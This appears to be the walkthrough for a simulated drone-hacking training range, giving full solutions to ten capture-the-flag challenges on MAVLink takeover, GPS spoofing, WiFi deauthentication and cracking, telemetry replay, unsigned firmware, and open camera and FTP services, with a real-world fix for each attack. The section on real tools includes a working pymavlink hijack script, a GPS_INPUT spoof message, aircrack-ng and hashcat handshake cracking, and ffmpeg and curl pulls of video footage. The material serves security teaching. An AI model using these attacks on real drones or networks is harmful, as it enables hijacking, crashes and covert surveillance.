# Rogue Rotor Walkthrough

A complete guide: setup, the big screen, the attack terminal, all 10
challenges, the free world, attacking with real tools, and fixes for common
problems.

> **Spoilers.** This page contains every solution. If you want to solve the
> challenges yourself, read parts 1 to 3, then use `hint` in the terminal.

Everything here is simulated. No command sends a radio signal or touches a
real drone, and real tools such as `aircrack-ng` have no effect on it.

- [1. Start the app](#1-start-the-app)
- [2. The big screen](#2-the-big-screen)
- [3. The attack terminal](#3-the-attack-terminal)
- [4. The 10 challenges](#4-the-10-challenges)
- [5. The free world](#5-the-free-world)
- [6. Attacking with real tools](#6-attacking-with-real-tools)
- [7. Running a class or demo](#7-running-a-class-or-demo)
- [8. Troubleshooting](#8-troubleshooting)

---

## 1. Start the app

You need Docker, a modern browser, and Python 3 on the attacker's machine.
From the project folder:

```bash
docker compose up --build
```

| Address | What it is |
|---|---|
| http://localhost:5000 | Dashboard: the 10 challenges with a built-in console |
| http://localhost:5000/screen | Big screen: one shared drone, attacked from terminals |

There are two ways to play, and they keep separate state:

- **Dashboard:** private to your browser. It counts solved challenges in
  "Vulnerabilities found".
- **Big screen + terminal:** one drone shared by everyone. Solving a
  challenge here does not change the dashboard's count.

The same commands work in both, except `targets`, `use`, `reset` and
`watch`, which are for the terminal. The dashboard has buttons instead.

## 2. The big screen

Open `/screen`, move the window to the large display and press
**start full screen**.

| Control | Key | Does |
|---|---|---|
| **reset scenario** button | `R` | Restart the current target from the beginning |
| | `C` | Change camera: chase, wide, ground |
| | `F` | Full screen on or off |
| | `H` | Hide or show the overlay |
| | `M` | Mute |
| Drag the view | | Orbit around the drone |

The overlay shows:

- **Top left:** the target, flight mode, whether the real operator is online,
  and whether the attacker has control.
- **Top right:** altitude, speed, battery, GPS health and geofence.
- **Bottom right:** a map. The dashed ring is the geofence; a red circle is
  where the drone wrongly believes it is.
- **Bottom left:** each attack command, for a few seconds.

Reset puts the *same* target back to its start and drops every attacker's
link. To change target, use the terminal.

## 3. The attack terminal

In Kali, WSL2 or any other shell:

```bash
curl -s http://localhost:5000/rotor -o rotor.py && python3 rotor.py
```

From another computer, replace `localhost` with the server's IP address.

| Command | Does |
|---|---|
| `help` | Name the areas you can work with. It never shows an attack command |
| `gps`, `wifi`, ... | An area's name alone describes what is possible there |
| `targets` | List the free world and all challenges |
| `use <name>` | Load one onto the big screen |
| `hint` | A question that points the right way |
| `status` | Current state of the target |
| `watch` | Live telemetry; `Ctrl+C` stops it |
| `reset` | Start the current target again |
| `exit` | Leave |

`Tab` completes the commands in this table, but not attacks. The console also
accepts other sensible phrasings, such as `mavlink connect` or `spoof gps`. Text after `#` is ignored, so you can paste the
blocks below as they are. Where a block says `# wait`, pause before
pasting the rest.

**Coordinates.** Home is `37.62313 -122.37898`, and the geofence is a circle
of 150 m around it. One step of `0.001` is about 111 m north-south or 88 m
east-west, so change only the third or fourth decimal. Changing `37` to
`38` moves the target 111 km.

---

## 4. The 10 challenges

| # | Name | Load with | Level |
|---|---|---|---|
| 1 | Open Skies | `use mavlink_beginner` | beginner |
| 2 | Mission Injection | `use mavlink_intermediate` | intermediate |
| 3 | Ghost Location | `use gps_beginner` | beginner |
| 4 | Slow Drift | `use gps_intermediate` | intermediate |
| 5 | Open Rogue AP | `use wifi_beginner` | beginner |
| 6 | Crack & Connect | `use wifi_intermediate` | intermediate |
| 7 | Replay Blindfold | `use telemetry_beginner` | beginner |
| 8 | Unsigned Update Backdoor | `use firmware_intermediate` | intermediate |
| 9 | Open Lens | `use camera_rtsp` | beginner |
| 10 | Loose Footage | `use camera_ftp` | beginner |

The terminal prints `*** OBJECTIVE COMPLETE ***` when you solve one.

### Challenge 1: Open Skies

**Goal:** take over a drone whose command link has no authentication.

```rotor
use mavlink_beginner
connect mavlink
arm
set_mode GUIDED
goto 37.6240 -122.3785 40
```

1. `connect mavlink` succeeds without asking who you are. That is the flaw.
2. `arm` starts the motors.
3. `GUIDED` mode lets the drone accept navigation commands.
4. `goto` flies it about 100 m north-east, to 40 m altitude.

**On screen:** the rotors spin up and blow dust, the lights turn red, and the
drone climbs away.

**If it is rejected:** arm first, set `GUIDED`, and stay within 150 m of home.

**Real-world fix:** MAVLink 2 message signing, so the drone ignores commands
that are not signed with the operator's key.

### Challenge 2: Mission Injection

**Goal:** steal a session token, then send the drone past its geofence.

```rotor
use mavlink_intermediate
mavlink sniff
connect mavlink --token <token>
arm
set_mode GUIDED
mission inject 37.6600 -122.3300 40
```

1. `mavlink sniff` prints a token, because telemetry is sent unencrypted.
   Type that value in place of `<token>`. It changes after every reset.
2. The token is all the drone checks, so you can now arm it.
3. `mission inject` uploads a waypoint about 6 km away. The upload path
   never compares it with the geofence.

**On screen:** the drone flies out through the glowing geofence wall, which
turns red.

**Real-world fix:** encrypt the link, use short-lived credentials, and check
the geofence on the aircraft for every route into the flight plan.

### Challenge 3: Ghost Location

**Goal:** make the drone believe it is more than 50 m from where it is.

```rotor
use gps_beginner
gps spoof 37.6250 -122.3800
```

The drone accepts any GPS fix with no plausibility check, so one command
moves its believed position more than 200 m.

**On screen:** a red hologram appears at the false position while the real
drone stays on the pad.

**Real-world fix:** compare GPS with inertial sensors, reject impossible
jumps, and use several satellite systems or authenticated signals.

### Challenge 4: Slow Drift

**Goal:** move the believed position more than 100 m without raising the
jump alarm, which triggers above 15 m per step.

```rotor
use gps_intermediate
gps drift 37.6250 -122.3800
gps drift 37.6250 -122.3800
gps drift 37.6250 -122.3800
gps drift 37.6250 -122.3800
gps drift 37.6250 -122.3800
gps drift 37.6250 -122.3800
gps drift 37.6250 -122.3800
gps drift 37.6250 -122.3800
```

Each command moves the fix 13.5 m, just under the limit. Eight of them add
up to 108 m. The detector looks at single jumps and never at the total.

**On screen:** the red hologram walks away from the drone step by step.

**Real-world fix:** also check accumulated drift against an independent
source, such as inertial navigation or visual odometry.

### Challenge 5: Open Rogue AP

**Goal:** remove the real operator from an open WiFi link and take its place.

```rotor
use wifi_beginner
wifi scan
wifi deauth operator-01
wifi connect --ssid DroneNet_4471
```

1. `wifi scan` shows the network name, `open` security and the operator.
2. `wifi deauth` disconnects the operator with forged frames.
3. The network has no password, so your controller simply joins.

**On screen:** a red shockwave leaves the attacker's antenna, then red data
packets stream from it to the drone.

**Real-world fix:** WPA3, which also protects management frames (802.11w)
against forged deauths.

### Challenge 6: Crack & Connect

**Goal:** get into a WPA2 link that has a weak password.

```rotor
use wifi_intermediate
wifi deauth operator-01
wifi capture handshake
wifi crack --wordlist common
wifi connect --ssid DroneNet_9902 --psk drone123
```

1. The deauth forces the operator to reconnect.
2. Reconnecting produces a handshake you can record.
3. The handshake lets you test passwords offline. This one is in a list of
   common passwords, so it is found: `drone123`.
4. Join with it.

**Real-world fix:** a long random passphrase, or WPA3, which prevents
offline guessing from a captured handshake.

### Challenge 7: Replay Blindfold

**Goal:** hide a real altitude loss from the operator.

This one runs against the clock: the drone starts at 60 m and sinks 1.6 m
every second. Capture a packet at once.

```rotor
use telemetry_beginner
capture packet altitude
# wait 33 seconds, until the real altitude is below 10 m
replay packet 1
```

1. The captured packet says the altitude is a healthy 60 m or so.
2. Watch **ALT** on the big screen, or run `watch`.
3. Replay it when the real altitude is under 10 m. You have about 6 seconds
   between 10 m and the ground.

**On screen:** the overlay shows the real altitude next to the frozen value
the operator sees. Then the drone hits the ground.

**Too early or too late?** Early is fine: wait and replay again. If you
captured the packet when the drone was already low, use `reset`.

**Real-world fix:** sequence numbers and timestamps inside signed messages,
so old packets are refused.

### Challenge 8: Unsigned Update Backdoor

**Goal:** install modified firmware and use it to remove the geofence.

```rotor
use firmware_intermediate
firmware check
firmware push 1.0.0-evil --unsigned --backdoor
backdoor bypass_geofence
goto 38.0 -123.0 40
```

1. `firmware check` shows that signatures are not required.
2. The modified image is accepted and adds a new command.
3. That command switches the geofence off.
4. A destination far outside the fence is now accepted.

**On screen:** the geofence shatters, and the drone flies off.

**Real-world fix:** signed firmware with secure boot, and rollback
protection.

---

### Challenge 9: Open Lens

**Goal:** watch and record the drone's live camera feed, which streams
over RTSP with no authentication.

```rotor
use camera_rtsp
rtsp scan
rtsp open
rtsp record
```

1. `rtsp scan` finds the RTSP payload stream on port 8554 with no auth.
2. `rtsp open` connects to the live H.264 feed — you now see what the
   operator sees.
3. `rtsp record` captures the feed to disk.

**The flag is inside the video.** Unlike the other challenges, this
fragment is **never shown on the dashboard** — it is burned into the camera
footage. You have to actually watch or record the feed and read the
`FLAG xxxxxx` text off the picture, then type it into the assembled flag in
place of the blanked-out `██████`.

**This is a real service.** Attack it with real video tools:

```bash
ffplay rtsp://HOST:8554/drone                                       # watch, read the flag off-screen
ffmpeg -rtsp_transport tcp -i rtsp://HOST:8554/drone -t 10 -c copy loot.mp4   # record, then open loot.mp4
```

**Real-world fix:** require authentication on the camera stream (and put
it on an encrypted link); never expose an open RTSP endpoint.

---

### Challenge 10: Loose Footage

**Goal:** log in to the drone's onboard storage, which runs FTP with
anonymous access, and download the recorded footage.

```rotor
use camera_ftp
ftp scan
ftp login
ftp list
ftp get flight_2024-11-03.mp4
```

1. `ftp scan` finds the FTP service on port 2121 with anonymous login on.
2. `ftp login` logs in as `anonymous` with no password.
3. `ftp list` shows the stored footage and logs.
4. `ftp get` pulls the recorded footage off the drone.

**This is a real service.** Instead of the console you can attack it with
a real FTP client:

```bash
curl ftp://HOST:2121/flight_2024-11-03.mp4 -o loot.mp4      # anonymous download
# or:  ftp HOST 2121   (user: anonymous, no password)  ->  ls  ->  get flight_2024-11-03.mp4
```

**Real-world fix:** disable anonymous FTP; require authentication and use
an encrypted transfer (SFTP/FTPS) for stored footage.

---

## 5. The free world

One drone on patrol, every attack available, no fixed goal. Attacks combine
and have physical results. This is what the big screen shows at first.

```
use world
```

**Taking control** needs a link first: `connect mavlink`, or the WiFi chain
in 5.5. GPS, WiFi and firmware attacks work without one.

### All attacks

| Command | Result |
|---|---|
| `scan` | List what can be attacked |
| `connect mavlink` / `disconnect` | Open or drop your command link |
| `arm` / `disarm` | Start or cut the motors. In mid-air, it falls |
| `takeoff [alt]` | Climb |
| `goto <lat> <lon> <alt>` | Fly to a point inside the geofence |
| `fly <direction> <metres>` | `north`, `south`, `east`, `west`, `up` or `down` |
| `orbit <radius> [alt]` | Circle the pad |
| `speed <m/s>` | 1 to 25 |
| `set_mode <mode>` | `AUTO` patrol, `GUIDED`, `LOITER` hold, `RTL` return home, `LAND` |
| `mission inject <lat> <lon> <alt>` | Fly to any point, ignoring the geofence |
| `dive` | Fly into the ground |
| `gps spoof <lat> <lon>` | False position at once |
| `gps drift <north_m> <east_m>` | False position, slowly |
| `gps jam` / `gps clear` | Remove GPS, or restore it |
| `wifi scan`, `deauth`, `capture`, `crack`, `connect` | The WiFi chain |
| `capture packet` / `replay packet <id>` / `replay stop` | Freeze the operator's altitude display |
| `firmware push <version> --unsigned --backdoor` | Install the backdoor |
| `backdoor bypass_geofence` | Remove the geofence |
| `backdoor motor_kill <1-4>` | Stop one motor |
| `backdoor battery_drain` | Force an emergency landing |
| `env sun <-10..60>` | Move the sun; negative is night |
| `recover` | New aircraft after a crash |

After `use`, `reset` or `recover`, give the drone about 10 seconds to take
off before attacking it.

### 5.1 Hijack and fly it yourself

<!-- expect: armed -->
```rotor
use world
connect mavlink
# wait 10 seconds
orbit 60 30
# wait 15 seconds
fly up 20
# wait 8 seconds
set_mode RTL
```

### 5.2 Knock it out of the sky

<!-- expect: crashed -->
```rotor
use world
# wait 12 seconds
connect mavlink
disarm
# wait 6 seconds
```

For a different crash, use `dive` instead of `disarm`. `recover` brings a
new aircraft.

### 5.3 Steer it with GPS alone

No command link is used here. The autopilot steers toward its next patrol
point, so a false position pushes the real drone the opposite way.

<!-- expect: gps_n -->
```rotor
use world
# wait 12 seconds
gps drift 40 0
# wait 20 seconds
```

The drone thinks it is 40 m further north than it is, so it flies 40 m too
far south, and no jump alarm would notice. `gps jam` is cruder: the drone
loses position and blows downwind. `gps clear` ends either one.

### 5.4 Trigger the failsafe

<!-- expect: mode=RTL -->
```rotor
use world
# wait 12 seconds
wifi deauth operator-01
# wait 4 seconds
```

With its operator gone, the drone returns home by itself. An attacker can
exploit that, because it makes the drone's path predictable. If you already
hold a command link, the failsafe does not trigger.

### 5.5 Full WiFi takeover

<!-- expect: rogue_connected -->
```rotor
use world
wifi scan
wifi deauth operator-01
# wait 13 seconds for the operator to reconnect
wifi capture handshake
wifi crack --wordlist common
wifi connect --ssid DroneNet_7301 --psk flyhigh1
```

The operator is locked out and you can fly the drone.

### 5.6 Escape the geofence

<!-- expect: fence_exempt -->
```rotor
use world
# wait 10 seconds
connect mavlink
speed 25
mission inject 37.6270 -122.3790 60
# wait 15 seconds
```

`goto` to the same point is rejected. The injected mission is not.

### 5.7 The complete attack

Blind the operator, install a backdoor, then destroy the aircraft while the
operator's display still shows a healthy altitude.

<!-- expect: crashed -->
```rotor
use world
# wait 12 seconds
capture packet
replay packet 1
firmware push 9.9-evil --unsigned --backdoor
backdoor bypass_geofence
backdoor motor_kill 2
# wait 8 seconds
```

Look at **ALT** on the big screen: the real altitude is 0 m, and the
operator still sees the old value.

### Scripted attacks

Save commands in a file, with `sleep <seconds>` between them:

```text
use world
sleep 12
connect mavlink
disarm
```

```bash
python3 rotor.py < attack.txt
```

---

## 6. Attacking with real tools

The free world is not only driven by the built-in console. It is a **real
MAVLink endpoint**, and it serves a **real WPA2 handshake**. You can put the
console away and use the same tools you would against real hardware. Only the
target is simulated, and nothing is transmitted over the air.

> **The line.** Everything here attacks the simulator over the network
> (localhost or the server's IP). The range never transmits: no over-the-air
> WiFi deauth, no GPS radio spoofing, nothing aimed at a network or device you
> do not own. Real radios against the real world are illegal and dangerous and
> are deliberately out of scope.

> **These earn flags.** Pulling off a real-tool attack against the Free World
> captures the matching challenge flag: an unauthenticated MAVLink takeover
> earns *Open Skies*, a mission upload past the fence earns *Mission Injection*,
> a `GPS_INPUT` spoof earns *Ghost Location* / *Slow Drift*, and cracking the
> handshake then joining earns *Crack & Connect*. Watch the big screen flash
> **FLAG CAPTURED** and the dashboard's `x/10` tick up. The deauth, telemetry and
> firmware challenges stay module commands (radio/firmware have no safe real
> equivalent here).

### 6.1 Fly it with MAVProxy / pymavlink / QGroundControl

The drone speaks MAVLink on **TCP 5760** and **UDP 14550** with no
authentication — that is the vulnerability, and it is why message signing
exists.

```bash
pip install MAVProxy            # if you do not have it
mavproxy.py --master=tcp:HOST:5760
```

At the `MAV>` prompt, this is a complete unauthenticated takeover:

```text
arm throttle
mode guided
takeoff 20
```

Watch the big screen: the drone arms and climbs, and the HUD flips to
`ATTACKER IN CONTROL`. QGroundControl works too — add a Comm Link of type TCP
to `HOST:5760`, or let it find the UDP stream on 14550.

A tiny `pymavlink` script does the same, which is the basis of a real
MAVLink exploit:

```python
from pymavlink import mavutil
m = mavutil.mavlink_connection("tcp:HOST:5760")
m.wait_heartbeat()
m.arducopter_arm()
m.set_mode("GUIDED")
m.mav.command_long_send(m.target_system, m.target_component,
    mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0, 0,0,0,0, 0,0, 25)
```

### 6.2 Spoof GPS with a real message

Send a `GPS_INPUT` message and the autopilot trusts it with no plausibility
check — a software GPS-spoofing feed, no radio involved:

```python
m.mav.gps_input_send(0,0,0,0,0, 3, int(37.6250*1e7), int(-122.3800*1e7), 30,
                     1,1, 0,0,0, 0,0,0, 12)
```

The believed position jumps on the map and the autopilot steers to "correct"
a position error that is not real.

### 6.3 Crack a real WiFi handshake

The range serves a genuine WPA2 four-way handshake. Recover its passphrase
offline with the real tools — this is maths over a file, not a transmission.

```bash
curl -s http://HOST:5000/range/DroneNet_7301.cap -o hs.cap
curl -s http://HOST:5000/range/wordlist.txt -o words.txt
aircrack-ng -w words.txt hs.cap
```

aircrack-ng prints `KEY FOUND! [ flyhigh1 ]`. That passphrase is the drone's
own, so you can walk straight from the real crack into taking the link:

```text
use world
wifi connect --ssid DroneNet_7301 --psk flyhigh1
```

Prefer hashcat? Convert with `hcxpcapngtool hs.cap -o hs.22000` and run
`hashcat -m 22000 hs.22000 words.txt`. (Your own longer wordlist works too;
the password is a common one.)

### 6.4 Real ArduPilot (SITL mode)

For the most authentic target, the range can run a genuine **ArduPilot SITL**
autopilot behind the same ports, so your tools fly the real flight code —
real prearm checks, real EKF, real failsafes.

```bash
# in docker-compose.yml: set WITH_SITL=1 (build arg) and ROTOR_SITL=launch
docker compose up --build
# or without Docker:
pip install -r requirements-sitl.txt
ROTOR_SITL=launch python3 app.py
```

Then attack `tcp:HOST:5760` with MAVProxy exactly as in 6.1. Because it is a
real autopilot, you will meet real behaviour: it may refuse to arm until the
EKF is ready, and modes behave as ArduCopter actually does. To point the range
at a SITL you are already running, set `ROTOR_SITL=tcp:127.0.0.1:5760` instead
of `launch`. Run `python3 sitlbridge.py` on its own to launch SITL and proxy
it without the web app.

The non-MAVLink attacks (WiFi, firmware, telemetry replay) stay in the default
range; SITL mode is specifically the MAVLink/flight autopilot.

### 6.5 Watch and record the RTSP camera

The payload camera is a real RTSP/H.264 service on **port 8554** with no
authentication — that is the whole vulnerability. Watch it in any player, and
record it exactly as you would exfiltrate a real drone's feed:

```bash
ffplay rtsp://HOST:8554/drone                                       # watch live
vlc rtsp://HOST:8554/drone                                          # or VLC
ffmpeg -rtsp_transport tcp -i rtsp://HOST:8554/drone -t 10 -c copy loot.mp4   # record
```

The moment a player starts the stream, the *Open Lens* flag is captured.

**Real-world fix:** authenticate the camera stream and carry it over an
encrypted link; never expose an open RTSP endpoint.

### 6.6 Pull footage over anonymous FTP

The drone's onboard storage is a real FTP service on **port 2121** with
anonymous login left enabled. List and download the recorded footage with any
FTP client:

```bash
curl ftp://HOST:2121/flight_2024-11-03.mp4 -o loot.mp4              # anonymous download
# or interactively:
ftp HOST 2121        # user: anonymous  (no password)  ->  ls  ->  get flight_2024-11-03.mp4
```

Downloading the footage captures the *Loose Footage* flag. (Behind a bridged
Docker network, set `ROTOR_FTP_MASQUERADE` to the host's address so passive
transfers point at a reachable IP.)

**Real-world fix:** disable anonymous FTP; require authentication and use
SFTP/FTPS for stored footage.

## 7. Running a class or demo

**Setup.** Put `/screen` on the projector. Attackers connect with the
server's IP address. Several people can attack the same drone at once, and
the screen shows who sent each command. Choose a name with
`python3 rotor.py --user alice`.

**A 45-minute plan**

| Time | Activity |
|---|---|
| 5 min | Show the free world on patrol, then crash it with 5.2 |
| 15 min | Challenges 1, 3, 5 and 7 (beginner) |
| 15 min | Challenges 2, 4, 6 and 8 (intermediate) |
| 5 min | The complete attack, 5.7 |
| 5 min | Discuss: which single fix would have stopped the most attacks? |

For individual work, have each student use the dashboard, because its state
is private. The big screen has one target for everyone.

**There is no login.** Anyone who can reach port 5000 can control the
simulated drone, so run it only on a network you trust.

---

## 8. Troubleshooting

| Problem | Fix |
|---|---|
| `Conflict. The container name "/drone-hack-range" is already in use` | An older copy is running: `docker rm -f drone-hack-range`, then start again |
| `not a git repository`, or Docker starts another project | You are in the wrong folder. `cd` into the project first |
| Page still shows the old version | Refresh with `Ctrl+Shift+R` |
| `Cannot use http://...` in the terminal | The app is not running, or the address is wrong. Try `python3 rotor.py --url http://<server-ip>:5000` |
| Other computers cannot connect | Allow port 5000 through the firewall. With WSL2, Windows may also need a port forward |
| `Rejected by geofence` | The point is over 150 m from home. Change only the third or fourth decimal |
| `No command link` | Run `connect mavlink` first |
| `Unrecognized command` | It may belong to another target. `help` shows what this one has |
| `The aircraft is wreckage` | `recover`, or reset on the big screen |
| `mavproxy.py: command not found` | `pip install MAVProxy` (it is separate from pymavlink) |
| MAVProxy / QGC will not connect | Check the app log shows the MAVLink endpoint, and that ports 5760/14550 are published (Docker) and open in the firewall |
| SITL will not arm | Real prearm checks. Wait for the EKF, then `arm throttle` in MAVProxy; the range relaxes `ARMING_CHECK` in launch mode |
| "3D too slow here" or "3D unavailable" on the dashboard | Turn on hardware acceleration in the browser, or choose VIEW: low |
| No sound | Press **start full screen** once; browsers block sound before a click. Then check `M` |

For just the solutions, see [SOLUTIONS.md](SOLUTIONS.md).
